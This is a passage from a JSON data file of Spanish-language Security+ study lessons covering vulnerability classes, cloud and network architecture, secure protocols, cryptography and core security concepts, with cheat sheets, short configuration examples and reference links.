        "Persiste / rebota / JS del lado del cliente"
      ],
      [
        "Corrección CSRF",
        "Tokens anti-CSRF, cookies SameSite"
      ],
      [
        "Corrección repetición",
        "Nonces y marcas de tiempo"
      ],
      [
        "Lista permitida > lista denegada",
        "Las listas de denegación pierden la siguiente evasión"
      ],
      [
        "Mínimo privilegio",
        "Solo el acceso necesario"
      ],
      [
        "Defensa en profundidad",
        "En capas; sin punto único de fallo"
      ]
    ],
    "examples": [
      {
        "code": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H   = 9,8 Crítico\n\nAV:N  ataque por la red\nAC:L  sin condiciones especiales\nPR:N  sin cuenta necesaria\nUI:N  sin interacción del usuario\nC/I/A:H  compromiso total",
        "explanation": "El vector te dice por qué es crítico: un atacante de red sin autenticar obtiene control total. CVSS v4.0 ya está publicado; lee sus vectores igual, con métricas suplementarias añadidas.",
        "title": "Leer un vector CVSS v3.1"
      }
    ],
    "further_reading": [
      {
        "title": "National Vulnerability Database",
        "url": "https://nvd.nist.gov/"
      },
      {
        "title": "Programa CVE",
        "url": "https://www.cve.org/"
      },
      {
        "title": "FIRST — Common Vulnerability Scoring System",
        "url": "https://www.first.org/cvss/"
      }
    ],
    "learn": [
      {
        "body": [
          "Un zero-day se explota antes de que el proveedor lo conozca o lo parchee, así que la respuesta es aislamiento y monitoreo en lugar de parcheo. Los desbordamientos de búfer escriben más allá de los límites de un búfer para secuestrar la ejecución, mitigados por lenguajes seguros, ASLR (que aleatoriza la disposición de memoria) y DEP/NX. Las condiciones de carrera (time-of-check to time-of-use) explotan la brecha entre una comprobación de seguridad y la acción que aprobó.",
          "Las fallas de inyección comparten una causa raíz: entrada no confiable tratada como código. La inyección SQL manipula bases de datos (corrección: consultas parametrizadas), el cross-site scripting inyecta scripts en los navegadores de las víctimas (corrección: codificación de salida más Content Security Policy), y la familia se extiende a inyección LDAP, inyección de plantillas y XXE, donde los analizadores XML resuelven entidades externas para leer archivos. El cross-site request forgery engaña a un navegador con sesión iniciada para acciones no deseadas, contrarrestado por tokens anti-CSRF.",
          "Los ataques de repetición reenvían datos válidos capturados, vencidos por nonces y marcas de tiempo. Los ataques de degradación fuerzan cripto más débil, contrarrestados por HSTS y aplicación de versiones. Los ataques de canal lateral extraen secretos del tiempo o del comportamiento de caché — la clase Spectre — mitigados con código de tiempo constante."
        ],
        "heading": "Clases de fallas por reconocer"
      },
      {
        "body": [
          "Valida la entrada contra una lista de valores conocidos buenos; las listas de denegación siempre pierden la siguiente evasión. Codifica la salida para su contexto para que los datos nunca puedan ejecutarse. Separa código de datos con consultas parametrizadas. Nada de esto es opcional: son las correcciones reales, no sugerencias.",
          "El mínimo privilegio concede solo el acceso que una tarea necesita, limitando el radio de impacto de cualquier compromiso. La defensa en profundidad capas controles para que un solo fallo nunca sea fatal. La reducción de superficie de ataque elimina lo que los atacantes podrían atacar en primer lugar. Y la «seguridad por oscuridad» — esconder detalles — falla en cuanto se descubre, así que úsala solo como una capa entre muchas, según el principio de Kerckhoffs."
        ],
        "heading": "Mitigaciones que funcionan"
      },
      {
        "body": [
          "Distintas técnicas encuentran distintas fallas. El análisis estático (SAST) lee código fuente buscando patrones como entrada sin sanitizar que llega a una consulta. Las pruebas dinámicas (DAST) atacan la aplicación en ejecución desde fuera. El análisis de composición de software verifica bibliotecas de terceros contra CVE conocidos, lo que importa porque la mayoría del código de aplicación hoy son dependencias de código abierto. El fuzzing alimenta entrada malformada para encontrar fallos que a menudo señalan errores de seguridad de memoria.",
          "Nada de esto reemplaza la revisión de diseño. El modelado de amenazas, por ejemplo con STRIDE, pregunta qué podría salir mal antes de que exista código y atrapa clases enteras de problemas, como una comprobación de autorización faltante en una API, que los escáneres luchan por ver. Usa las comprobaciones automatizadas baratas en cada commit y reserva la revisión manual y las pruebas de penetración para los componentes de mayor riesgo."
        ],
        "heading": "Encontrar vulnerabilidades antes que los atacantes"
      }
    ],
    "overview": [
      "Las vulnerabilidades son la materia prima de todo ataque, y Security+ evalúa si puedes nombrar la clase de falla, explicar cómo se explota y enunciar la corrección. Memorizar CVE individuales es inútil; reconocer que entrada sin sanitizar más SQL construido con cadenas equivale a inyección es la habilidad.",
      "Esta lección cubre las principales clases de vulnerabilidades — zero-days, desbordamientos de búfer, condiciones de carrera, fallas de inyección (SQL, XSS, CSRF, XXE, LDAP, plantillas), debilidades criptográficas y de protocolo — y las mitigaciones que realmente funcionan: validación de entrada, consultas parametrizadas, codificación de salida, mínimo privilegio y defensa en profundidad."
    ]
  },
  "cy-cloud-arch": {
    "cheatSheet": [
      [
        "IaaS / PaaS / SaaS",
        "Gestionas el SO / el código / datos+acceso"
      ],
      [
        "Causa n.º 1 de brechas en la nube",
        "Mala configuración del cliente"
      ],
      [
        "CSPM",
        "Análisis continuo de malas configuraciones"
      ],
      [
        "Hipervisor tipo 1 / 2",
        "Metal desnudo / sobre el SO anfitrión"
      ],
      [
        "Escape de VM",
        "El invitado se escapa al hipervisor"
      ],
      [
        "Riesgo de contenedores",
        "Kernel compartido; ejecutar como no root"
      ],
      [
        "Imagen dorada",
        "Plantilla aprobada y endurecida"
      ],
      [
        "Infraestructura inmutable",
        "Reemplazar, no parchear"
      ],
      [
        "Regla de secretos",
        "Inyectar en ejecución, nunca incrustar"
      ],
      [
        "Confianza cero",
        "Nunca confiar, siempre verificar"
      ]
    ],
    "examples": [
      {
        "code": "Carga de trabajo: aplicación web en VM IaaS\nProveedor: centro de datos físico, anfitriones, hipervisor, tejido de red\nCliente:   parches del SO invitado, reglas del cortafuegos, IAM, código de la app, datos, claves de cifrado\n\nLa misma app en un servicio PaaS gestionado:\nEl proveedor añade: parches del SO y del runtime\nEl cliente conserva: IAM, código de la app, datos, configuración",
        "explanation": "Subir en la pila entrega más capas al proveedor, pero la identidad, los datos y la configuración siempre quedan con el cliente; ahí ocurren la mayoría de las brechas en la nube.",
        "title": "Responsabilidad compartida para una carga de trabajo"
      }
    ],
    "further_reading": [
      {
        "title": "AWS Well-Architected Framework",
        "url": "https://docs.aws.amazon.com/wellarchitected/latest/userguide/"
      },
      {
        "title": "Microsoft Cloud Adoption Framework",
        "url": "https://learn.microsoft.com/en-us/azure/cloud-adoption-framework/"
      },
      {
        "title": "Google Cloud Architecture Framework",
        "url": "https://cloud.google.com/architecture/framework"
      }
    ],
    "learn": [
      {
        "body": [
          "IaaS alquila infraestructura en bruto (gestionas el sistema operativo hacia arriba), PaaS alquila una plataforma (gestionas el código y los datos), SaaS alquila software terminado (gestionas usuarios, accesos y datos). Cuanto más alta la pila, menos controlas, y más asegura el proveedor. Las nubes públicas son multiinquilino y compartidas, las privadas son dedicadas, la híbrida mezcla ambas y las comunitarias sirven a organizaciones pares.",
          "Las malas configuraciones —buckets de almacenamiento públicos, grupos de seguridad abiertos, claves expuestas— causan más brechas que los zero-days. La gestión de la postura de seguridad en la nube (CSPM) las busca continuamente. Las migraciones «lift-and-shift» mueven las cargas de trabajo sin cambios, lo que es rápido pero traslada las debilidades locales a la nube."
        ],
        "heading": "Modelos y la línea compartida"
      },
      {
        "body": [
          "Los hipervisores de tipo 1 se ejecutan sobre el metal desnudo, mientras que los de tipo 2 se ejecutan sobre un sistema operativo anfitrión. La proliferación de VM —máquinas virtuales sin seguimiento ni parches— es un fallo de gestión de activos, y el escape de VM (el invitado que se escapa al hipervisor) es raro pero catastrófico. Los contenedores comparten el kernel del anfitrión, así que un error del kernel libera a todos los contenedores del anfitrión: ejecútalos como no root, mantén imágenes mínimas y analízalas en CI.",
          "Endurece con imágenes doradas (plantillas aprobadas), infraestructura inmutable (reemplazar en vez de parchear), análisis de infraestructura como código y secretos inyectados en tiempo de ejecución, nunca incrustados en las imágenes. La confianza cero («nunca confiar, siempre verificar») reemplaza la red plana de la era VPN por un acceso por solicitud, consciente de la identidad; la microsegmentación y las mallas de servicios (TLS mutuo entre servicios) son su expresión en la red."
        ],
        "heading": "Virtualización, contenedores y confianza cero"
      },
      {
        "body": [
          "La mayoría de las brechas en la nube provienen de la configuración, no de ataques contra el proveedor. Los errores recurrentes son buckets o blobs de almacenamiento dejados públicos, permisos IAM demasiado amplios como acciones comodín o roles de administración sin usar, claves de acceso de larga duración confirmadas en el código, grupos de seguridad abiertos a 0.0.0.0/0 en puertos de gestión y registros que nunca se activaron, de modo que no queda constancia cuando algo sale mal.",
          "Las soluciones son sobre todo barreras de protección, no heroísmo: bloquea el acceso público a nivel de cuenta, impone el privilegio mínimo con políticas revisadas por herramientas como IAM Access Analyzer, usa roles y credenciales de corta duración en vez de claves, analiza la infraestructura como código antes del despliegue y ejecuta controles continuos de postura (CSPM) que alerten cuando un recurso se desvíe de la línea base."
        ],
        "heading": "Malas configuraciones frecuentes en la nube"
      }
    ],
    "overview": [
      "La seguridad en la nube empieza con una verdad incómoda: la mayoría de las brechas en la nube son una mala configuración del cliente, no un fallo del proveedor. El modelo de responsabilidad compartida traza la línea, y Security+ espera que la traces de forma distinta para IaaS, PaaS y SaaS.",
      "Esta lección cubre los modelos de servicio y despliegue en la nube, la seguridad de la virtualización y los contenedores, y la dirección de confianza cero (zero trust) hacia la que avanza la arquitectura moderna, además de los controles prácticos (CSPM, imágenes doradas, gestión de secretos) que mantienen seguros los entornos en la nube."
    ]
  },
  "cy-net-arch": {
    "cheatSheet": [
      [
        "DMZ",
        "Red intermedia; cortafuegos en ambos lados"
      ],
      [
        "Nunca en la DMZ",
        "Las bases de datos"
      ],
      [
        "Objetivo de la segmentación",
        "Limitar el movimiento lateral"
      ],
      [
        "Host bastión",
        "Única entrada admin endurecida"
      ],
      [
        "Honeypot",
        "Señuelo; cualquier contacto = alerta"
      ],
      [
        "Honeytoken",
        "Credencial falsa como trampa"
      ],
      [
        "Aislamiento físico",
        "Ningún camino de red en absoluto"
      ],
      [
        "Diodo de datos",
        "Flujo unidireccional en el hardware"
      ],
      [
        "WAF",
        "Filtra ataques HTTP"
      ],
      [
        "IDS frente a IPS",
        "Solo alertar frente a bloquear en línea"
      ]
    ],
    "examples": [
      {
        "code": "Zona      Entrante permitido desde     Puertos\n--------  ---------------------------  ---------\nDMZ/web   Internet                     443\nApp       Solo nivel web               8443\nBD        Solo nivel app               5432\nGestión   Solo host de salto admin     22, 3389\nDefecto   denegar todo, registrar denegaciones",
        "explanation": "Cada nivel habla solo con su vecino, de modo que un servidor web comprometido no puede alcanzar la base de datos directamente. La denegación por defecto y el registro hacen visible el movimiento lateral.",
        "title": "Reglas de segmentación de tres niveles"
      }
    ],
    "further_reading": [
      {
        "title": "NIST SP 800-41 Rev. 1: directrices sobre cortafuegos y su política",
        "url": "https://csrc.nist.gov/pubs/sp/800/41/r1/final"
      },
      {
        "title": "Modelo de madurez de confianza cero de CISA",
        "url": "https://www.cisa.gov/zero-trust-maturity-model"
      },
      {
        "title": "NIST SP 800-207: arquitectura de confianza cero",
        "url": "https://csrc.nist.gov/pubs/sp/800/207/final"
      }
    ],
    "learn": [
      {
        "body": [
          "Una DMZ (subred filtrada) es una red intermedia entre Internet y la LAN interna, protegida por cortafuegos en ambos lados. Ahí pertenecen los servidores web, los relés de correo y los concentradores VPN; las bases de datos nunca: si un host de la DMZ cae, los datos permanecen dentro.",
          "La segmentación limita el movimiento lateral y el radio de impacto: un portátil comprometido nunca debería alcanzar la tecnología operacional. Las VLAN separan en la capa 2 (cuidado con el salto de VLAN por doble etiquetado) mientras que las subredes separan en la capa 3, y la microsegmentación lleva la política hasta cargas de trabajo individuales. Un host de salto (bastión) es el único punto de entrada endurecido para la administración: protégelo con MFA, registra todo y nunca uses RDP hacia los servidores directamente desde las VLAN de usuarios."
        ],
        "heading": "Zonas y segmentación"
      },
      {
        "body": [
          "Los honeypots son sistemas señuelo que alertan en cuanto se tocan: ningún usuario legítimo lo haría, así que la señal es casi pura. Las honeynets escalan la idea a redes falsas enteras, y los honeytokens son credenciales o archivos falsos (una clave AWS falsa en el código) que disparan una alerta inmediata. Los aislamientos físicos aíslan sin ningún camino de red (aunque los USB y los internos los puentean), mientras que los diodos de datos imponen un flujo unidireccional en el hardware.",
          "Los cortafuegos con estado siguen las conexiones en vez de juzgar paquetes aislados, y las políticas de zonas deniegan por defecto entre zonas de confianza. Un WAF filtra ataques de la capa HTTP frente a las aplicaciones web, un IDS solo alerta mientras que un IPS bloquea en línea (ajústalo primero en modo IDS para evitar caídas por falsos positivos), y los proxies inversos terminan las conexiones de los clientes para que los servidores de origen permanezcan ocultos."
        ],
        "heading": "Engaño, aislamiento y cumplimiento"
      },
      {
        "body": [
          "Un diagrama de segmentación es una afirmación; las pruebas lo convierten en evidencia. Desde un host de cada zona, intenta alcanzar los servicios que el diseño dice que deben estar bloqueados, por ejemplo el puerto de la base de datos desde la VLAN de usuarios, y confirma que la conexión falla y que el cortafuegos registra la denegación. Herramientas como nmap desde dentro de cada segmento, o la simulación automatizada de brechas y ataques, lo hacen repetible.",
          "Vuelve a probar después de los cambios. Las reglas se acumulan con el tiempo: un «any-any» temporal añadido para una migración, un grupo de objetos demasiado amplio, una ruta VPN olvidada. Una revisión regular de reglas que elimine las no usadas y las eclipsadas, combinada con un control de cambios que exija un responsable del negocio para cada regla, mantiene la segmentación que el diseño pretendía."
        ],
        "heading": "Verificar que la segmentación funciona"
      }
    ],
    "overview": [
      "La arquitectura de red es donde la política de seguridad se convierte en geografía: qué está en la DMZ, qué VLAN pueden alcanzarse entre sí y dónde está el único punto de entrada vigilado. Si la topología es correcta, la mayoría de los ataques se quedan sin camino.",
      "Esta lección cubre las DMZ, la segmentación (VLAN, microsegmentación), los hosts bastión, el engaño (honeypots, honeynets, honeytokens), los aislamientos físicos (air gaps) y los diodos de datos, y los conceptos de cortafuegos e IDS/IPS que hacen cumplir todo ello."
    ]
  },
  "cy-secure-proto": {
    "cheatSheet": [
      [
        "TLS 1.3",
        "Más rápido, cifrados débiles abandonados"
      ],
      [
        "HSTS",
        "Fuerza HTTPS, bloquea la degradación"
      ],
      [
        "S/MIME",
        "Cifrado + firma de correo"
      ],
      [
        "SFTP frente a FTPS",
        "Sobre SSH:22 frente a FTP sobre TLS"
      ],
      [
        "SNMPv3",
        "Añade autenticación + cifrado"
      ],
      [
        "Túnel / ESP IPSec",
        "Paquete entero / cifrar+autenticar"
      ],
      [
        "Túnel dividido frente a completo",
        "Solo corporativo frente a todo el tráfico por VPN"
      ],
      [
        "SAE de WPA3",
        "Resiste diccionarios fuera de línea"
      ],
      [
        "Enterprise frente a Personal",
        "802.1X por usuario frente a PSK compartida"
      ],
      [
        "Gemelo malvado",
        "AP falso que clona un SSID real"
      ],
      [
        "Mitigación de desautenticación",
        "Tramas de gestión protegidas 802.11w"
      ]
    ],
    "examples": [
      {
        "code": "Inseguro   Puerto  Reemplazar con      Puerto\n---------  ------  ------------------  ------\nTelnet     23      SSH                 22\nFTP        21      SFTP / FTPS         22 / 990\nHTTP       80      HTTPS (TLS 1.2+)    443\nLDAP       389     LDAPS               636\nSNMPv1/2c  161     SNMPv3 (authPriv)   161\nPOP3/IMAP  110/143 POP3S/IMAPS         995/993",
        "explanation": "Los protocolos heredados envían las credenciales en texto claro. Sus versiones seguras añaden cifrado y autenticación, normalmente en otro puerto.",
        "title": "Reemplazos de protocolos inseguros"
      }
    ],
    "further_reading": [
      {
        "title": "RFC 8446: el protocolo Transport Layer Security (TLS) versión 1.3",
        "url": "https://www.rfc-editor.org/info/rfc8446/"
      },
      {
        "title": "RFC 4301: arquitectura de seguridad para el protocolo de Internet",
        "url": "https://www.rfc-editor.org/info/rfc4301/"
      },
      {
        "title": "Mozilla — TLS del lado del servidor",
        "url": "https://wiki.mozilla.org/Security/Server_Side_TLS"
      }
    ],
    "learn": [
      {
        "body": [
          "TLS proporciona confidencialidad, integridad y autenticación del servidor; la versión 1.3 es más rápida, abandona los cifrados débiles y cifra más del saludo: desactiva SSL y todo lo inferior a 1.2. Las autoridades de certificación avalan las claves públicas, las cabeceras HSTS fuerzan a los navegadores a usar HTTPS (derrotando los ataques de degradación), y la fijación de certificados hace que una app confíe solo en certificados específicos sin importar el almacén de CA.",
          "SSH reemplaza a Telnet en texto claro para todo, SFTP (sobre SSH) supera a FTPS (FTP sobre TLS) para transferir archivos, SNMPv3 añade la autenticación y el cifrado que les faltan a las cadenas de comunidad de v1/v2c, LDAPS cifra las consultas de directorio, y DNSSEC valida las respuestas DNS contra el envenenamiento de caché. El modo ESP de IPSec (cifrar más autenticar) en modo túnel es la construcción estándar de la VPN sitio a sitio."
        ],
        "heading": "TLS, certificados y servicios seguros"
      },
      {
        "body": [
          "Las VPN de túnel dividido envían solo el tráfico corporativo por el túnel (más rápido), mientras que el túnel completo envía todo (inspeccionable y controlado). Las VPN sitio a sitio enlazan redes; las de acceso remoto enlazan usuarios itinerantes. La VPN siempre activa se conecta antes del inicio de sesión del usuario, de modo que la política y los parches se aplican fuera de la red.",
          "WPA3 reemplaza los saludos rompibles de WPA2 con SAE, que resiste los ataques de diccionario fuera de línea; WPA2-Enterprise añade autenticación 802.1X por usuario vía RADIUS en vez de una única PSK compartida. Los puntos de acceso no autorizados y los gemelos malvados (evil twins, AP falsos que clonan un SSID real) se contrarrestan con prevención de intrusiones inalámbrica y NAC en el lado cableado. Los ataques de desautenticación falsifican tramas de desconexión para capturar saludos: las tramas de gestión protegidas 802.11w los mitigan. Bluetooth y NFC traen riesgos de corto alcance (intercepción de emparejamiento, ataques de retransmisión); mantén apagado el modo detectable."
        ],
        "heading": "Diseños VPN e inalámbricos"
      },
      {
        "body": [
          "Una buena elección de protocolo se socava fácilmente con ajustes débiles, así que prueba lo que un servidor ofrece realmente. `openssl s_client -connect host:443 -tls1_1` debería fallar en un servidor moderno, y herramientas como testssl.sh o la prueba Qualys SSL Labs enumeran las versiones de protocolo admitidas, los conjuntos de cifrado, los problemas de la cadena de certificados y la falta de HSTS.",
          "Una línea base sólida hoy es solo TLS 1.2 y 1.3, intercambio de claves con secreto hacia adelante (ECDHE), cifrados AEAD como AES-GCM o ChaCha20-Poly1305, una cadena de certificados completa, certificados renovados automáticamente antes de caducar y HSTS en los servicios web. Desactiva los protocolos antiguos como SSL 3.0, TLS 1.0 y 1.1 en todas partes, incluidos los servicios internos fáciles de olvidar."
        ],
        "heading": "Comprobar una configuración TLS"
      }
    ],
    "overview": [
      "Los protocolos son promesas sobre cómo se mueven los datos, y las versiones seguras de los protocolos familiares son donde vive la mayor parte de la seguridad diaria: la S que convierte HTTP en HTTPS, el 3 que convierte SNMPv2c en SNMPv3, el túnel que convierte el acceso remoto de una exposición en un no-evento.",
      "Esta lección cubre TLS y los certificados, los protocolos seguros de gestión y transferencia de archivos, IPSec, los diseños VPN y la seguridad inalámbrica desde WPA3 hasta Bluetooth: el conocimiento de protocolos que Security+ examina directamente."
    ]
  },
  "cy-crypto": {
    "cheatSheet": [
      [
        "Diffie-Hellman",
        "Acordar un secreto por un canal público"
      ],
      [
        "Sobre digital",
        "Clave de mensaje simétrica, cifrada asimétricamente"
      ],
      [
        "DV / OV / EV",
        "Validación de dominio / organización / extendida"
      ],
      [
        "Comodín frente a SAN",
        "Subdominios *.dominio frente a varios nombres distintos"
      ],
      [
        "Autofirmado",
        "Cifra bien; sin aval confiable"
      ],
      [
        "Depósito de claves",
        "Un tercero guarda copias para recuperación"
      ],
      [
        "HSM frente a TPM",
        "Bóveda de red frente a chip de placa base"
      ],
      [
        "AES-GCM",
        "Cifrado autenticado: confidencialidad + integridad"
      ],
      [
        "Pasos de la firma",
        "Hash, luego cifrar el hash con la clave privada"
      ],
      [
        "Validación de cadena",
        "Hoja → intermedio → raíz confiable"
      ],
      [
        "Fijación",
        "La app acepta solo una clave específica"
      ],
      [
        "ECC P-256",
        "≈ fuerza RSA-3072, mucho menos cómputo"
      ]
    ],
    "examples": [
      {
        "code": "$ echo -n 'hello' | sha256sum\n2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824   (unidireccional)\n\n$ openssl enc -aes-256-gcm ...          # reversible con la clave (confidencialidad)\n$ openssl dgst -sha256 -sign key.pem file  # la clave privada firma, la pública verifica (integridad + origen)",
        "explanation": "El hashing prueba que el contenido no cambió, el cifrado lo oculta y una firma prueba quién lo produjo. Las contraseñas se almacenan con hashes lentos con sal (Argon2id, bcrypt), nunca cifradas.",
        "title": "Hashing frente a cifrado frente a firma"
      }
    ],
    "further_reading": [
      {
        "title": "NIST SP 800-175B Rev. 1: guía para usar estándares criptográficos",
        "url": "https://csrc.nist.gov/pubs/sp/800/175/b/r1/final"
      },
      {
        "title": "RFC 5280: infraestructura de clave pública de Internet X.509, perfil de certificado y CRL",
        "url": "https://www.rfc-editor.org/info/rfc5280/"
      },
      {
        "title": "OWASP — hoja de referencia de almacenamiento criptográfico",
        "url": "https://cheatsheetseries.owasp.org/cheatsheets/Cryptographic_Storage_Cheat_Sheet.html"
      }
    ],
    "learn": [
      {
        "body": [
          "Dos partes que nunca se han conocido pueden aun así acordar un secreto por un canal público usando Diffie-Hellman: cada una combina un valor privado con el valor público de la otra, y ambas llegan al mismo secreto mientras los espías no pueden. Resuelve la distribución de claves sin transmitir nunca la clave misma.",
          "Los sistemas reales rara vez usan un solo tipo de cifrado. Un sobre digital cifra el mensaje con una clave simétrica rápida y luego cifra esa clave con la clave pública del destinatario: velocidad simétrica para los datos en masa, comodidad asimétrica para la clave. Los saludos TLS funcionan igual, y las claves efímeras por sesión dan secreto hacia adelante perfecto.",
          "Los cifrados por bloques como AES cifran trozos de tamaño fijo; los cifrados de flujo cifran bit a bit. Prefiere modos autenticados como AES-GCM, que agrupan confidencialidad e integridad, frente al CBC simple, que necesita un HMAC separado para detectar manipulaciones. Y recuerda la división fundamental: el hashing es unidireccional sin clave, el cifrado es reversible con una."
        ],
        "heading": "Acordar secretos y mezclar cifrados"
      },
      {
        "body": [
          "Un certificado vincula una clave pública a una identidad, avalada por una autoridad de certificación. Los certificados de validación de dominio (DV) solo prueban el control del dominio; los de validación de organización (OV) verifican la empresa; los de validación extendida (EV) examinan rigurosamente. Los tres cifran idénticamente: la diferencia es cuánta identidad se comprobó.",
          "Elige comodines (*.example.com) para muchos subdominios de un dominio, y certificados SAN cuando un certificado debe cubrir varios nombres distintos. Los certificados autofirmados cifran bien, pero ningún tercero confiable los avala, así que los navegadores advierten: aceptable en un laboratorio, no en producción.",
          "La confianza baja por una cadena: la hoja fue firmada por un intermedio, firmado por una raíz en la que tu sistema confía. Los intermedios existen para que la clave raíz pueda permanecer fuera de línea; si un intermedio se compromete, puede revocarse sin reemplazar la raíz. La fijación de certificados va más lejos —una app acepta solo una clave específica—, derrotando ataques de CA fraudulenta a costa de rotaciones dolorosas."
        ],
        "heading": "Certificados y la PKI que los respalda"
      },
      {
        "body": [
          "Una firma digital es un hash del mensaje cifrado con la clave privada del remitente. La verificación descifra con la clave pública, vuelve a aplicar el hash y compara. Prueba origen e integridad, pero no confidencialidad, ya que cualquiera puede leer un mensaje firmado.",
          "Las claves necesitan hogares y ciclos de vida. Un módulo de seguridad de hardware (HSM) es una bóveda conectada a la red que sirve claves a muchos sistemas; un TPM es un chip que vincula claves a una sola placa base. Rota las claves según un calendario e inmediatamente ante una sospecha de compromiso, y nunca las incrustes en el software entregado: quien descargue la app posee la clave.",
          "La criptografía de curva elíptica da más fuerza por bit que RSA: una curva de 256 bits rivaliza con RSA-3072, por lo que ECC domina en teléfonos y dispositivos restringidos. Y cuando el secreto también debe ocultar la existencia misma del mensaje, la esteganografía esconde datos dentro de archivos inocentes, pero, a diferencia del cifrado, no ofrece ninguna garantía matemática una vez descubierta."
        ],
        "heading": "Claves, firmas y dónde viven"
      }
    ],
    "overview": [
      "La criptografía es la maquinaria silenciosa bajo casi cada control de seguridad: el TLS que protege un inicio de sesión, el hash que prueba que un archivo está intacto, la firma que hace confiable una actualización de software. Security+ espera que conozcas no solo los nombres, sino también cuándo encaja cada herramienta.",
      "Esta lección cubre cómo los desconocidos acuerdan secretos (intercambio de claves), cómo el cifrado híbrido obtiene lo mejor de ambos mundos, qué prueban realmente los certificados y cómo las piezas —cifrados, hashes, firmas— se combinan en sistemas funcionales."
    ]
  },
  "cy-concepts": {
    "cheatSheet": [
      [
        "Ransomware cifrando archivos",
        "Disponibilidad (+ confidencialidad si robados)"
      ],
      [
        "Saldos erróneos, sin caída",
        "Integridad"
      ],
      [
        "DDoS en la tienda web",
        "Disponibilidad"
      ],
      [
        "Credenciales HTTP espiadas",
        "Confidencialidad"
      ],
      [
        "AAA",
        "Autenticar, autorizar, registrar"
      ],
      [
        "Denegación implícita",
        "Denegar salvo permiso explícito"
      ],
      [
        "Confianza cero",
        "Nunca confiar, siempre verificar, continuamente"
      ],
      [
        "Microsegmentación",
        "Zonas diminutas aisladas limitan el movimiento lateral"
      ],
      [
        "Bolardos / esclusa / Faraday",
        "Antiariete / anti-seguimiento / antirradio"
      ],
      [
        "FAR frente a FRR",
        "Admitir erróneamente frente a denegar erróneamente; el CER compara"
      ],
      [
        "Trampa biométrica",
        "No se puede revocar una huella"
      ],
      [
        "Separación de funciones",
        "Ninguna persona sola completa el fraude"
      ],
      [
        "Vacaciones obligatorias",
        "El fraude que necesita cobertura se deshace"
      ]
    ],
    "examples": [
      {
        "code": "Activo: base de datos de clientes\nPolítica   clasificación de datos, revisiones de acceso\nFísica     centro de datos controlado por credencial\nPerímetro  cortafuegos, WAF\nRed        BD en subred aislada\nHost       SO endurecido, EDR\nApp        consultas parametrizadas, usuario BD de privilegio mínimo\nDatos      cifrado en reposo, enmascaramiento de columnas",
        "explanation": "Ninguna capa sola es perfecta; un atacante que evita el WAF aún se encuentra con el privilegio mínimo y el cifrado.",
        "title": "Defensa en profundidad alrededor de un activo"
      }
    ],
    "further_reading": [
      {
        "title": "Marco de Ciberseguridad del NIST",
        "url": "https://www.nist.gov/cyberframework"
      },
      {
        "title": "Certificación CompTIA Security+",
        "url": "https://www.comptia.org/en-us/certifications/security/"
      },
      {
        "title": "ISO/IEC 27001 — gestión de la seguridad de la información",
        "url": "https://www.iso.org/standard/27001"
      }
    ],
    "learn": [
      {
        "body": [
          "La confidencialidad mantiene los secretos en secreto, la integridad mantiene los datos confiables, la disponibilidad mantiene los sistemas alcanzables. El ransomware que cifra tus archivos ataca la disponibilidad; cuando también los roba para una doble extorsión, la confidencialidad también cae. Una base de datos con saldos erróneos pero sin caída es un fallo de integridad, y solo una copia limpia verificada la restaura, no cualquier copia de seguridad.",
          "La redundancia —RAID, clústeres, generadores— compra disponibilidad. Los hashes, las sumas de verificación y el control de versiones compran integridad detectando cambios. El cifrado compra confidencialidad. La mayoría de los controles reales sirven principalmente a un objetivo; saber cuál te dice qué rompe realmente un ataque dado.",
          "AAA separa tres preguntas: autenticación (probar quién eres), autorización (qué puedes hacer) y registro (una constancia de lo que hiciste). Una credencial que abre la puerta pero no registra nada falló en el registro, y sin esa constancia la respuesta a incidentes está ciega. La autorización debería denegar implícitamente por defecto: nada está permitido salvo concesión explícita."
        ],
        "heading": "CIA y AAA en la práctica"
      },
      {
        "body": [
          "El viejo modelo del castillo y el foso confiaba en todo lo que estaba dentro de la red. La confianza cero no supone ninguna confianza implícita por ubicación: cada solicitud se verifica continuamente, según la identidad, la salud del dispositivo y el contexto. Un portátil comprometido en la LAN no obtiene ningún pase libre.",
          "La microsegmentación corta la red en zonas diminutas y aisladas, de modo que penetrar una no abre el resto. La validación continua vuelve a comprobar durante toda la sesión en vez de una sola vez al iniciar sesión. El motor de políticas decide, el administrador configura y el punto de aplicación aplica: las tres piezas lógicas de una arquitectura NIST 800-207.",
          "La defensa en profundidad apila controles para que un fallo no sea una brecha: si el phishing vence a la formación, MFA y EDR aún se interponen. «Suponer la brecha» diseña la detección, la segmentación y el privilegio mínimo como si los atacantes ya estuvieran dentro, porque eventualmente lo estarán."
        ],
        "heading": "Confianza cero y defensa en capas"
      },
      {
        "body": [
          "Los controles físicos son la capa más externa. Los bolardos detienen vehículos ariete; una esclusa —dos puertas entrelazadas donde la segunda se abre solo tras cerrarse la primera— derrota el seguimiento pegado (tailgating); una jaula de Faraday bloquea todas las señales de radio para salas donde preocupa la exfiltración inalámbrica. Los cables de seguridad disuaden el robo oportunista de portátiles, y los registros de visitantes con escoltas mantienen responsables a los no empleados.",
          "La biometría autentica «algo que eres»: huella, iris, rostro, voz. Dos tasas de error la gobiernan —la tasa de falsa aceptación (admitir erróneamente) y la tasa de falso rechazo (denegar erróneamente)— y bajar una sube la otra. La tasa de error cruzado, donde ambas son iguales, permite comparar sistemas objetivamente.",
          "La trampa de la biometría es la permanencia: no puedes revocar una huella comprometida. Úsala por comodidad y combínala con algo revocable —un PIN o un token— donde lo que está en juego es alto."
        ],
        "heading": "Seguridad física y biometría"
      },
      {
        "body": [
          "La separación de funciones divide las tareas críticas para que ninguna persona sola pueda completar un fraude: quien aprueba los pagos no puede también emitirlos. El doble control va más lejos, exigiendo dos personas autorizadas para una acción sensible, como en las ceremonias de claves y las grandes transferencias.",
          "La rotación de puestos expone el fraude poniendo ojos frescos en un rol, y las vacaciones obligatorias fuerzan una pausa en cualquier esquema que necesite cobertura constante: ambos son controles antifraude clásicos, especialmente en finanzas. La «necesidad de saber» limita el acceso a la información a quienes su rol lo requiere.",
          "Estos principios se componen: la clasificación etiqueta los datos, la necesidad de saber limita quién los ve, el privilegio mínimo limita qué pueden hacer con ellos, y la separación de funciones garantiza que ninguna persona controle toda la cadena."
        ],
        "heading": "Principios de diseño que previenen el fraude"
      }
    ],
    "overview": [
      "Antes que cualquier herramienta o protocolo, la seguridad descansa en un puñado de ideas que aparecen en cada examen y en cada revisión de diseño real: qué proteges (la tríada CIA), quién entra (AAA) y cómo organizas la confianza (confianza cero, defensa en profundidad, privilegio mínimo).",
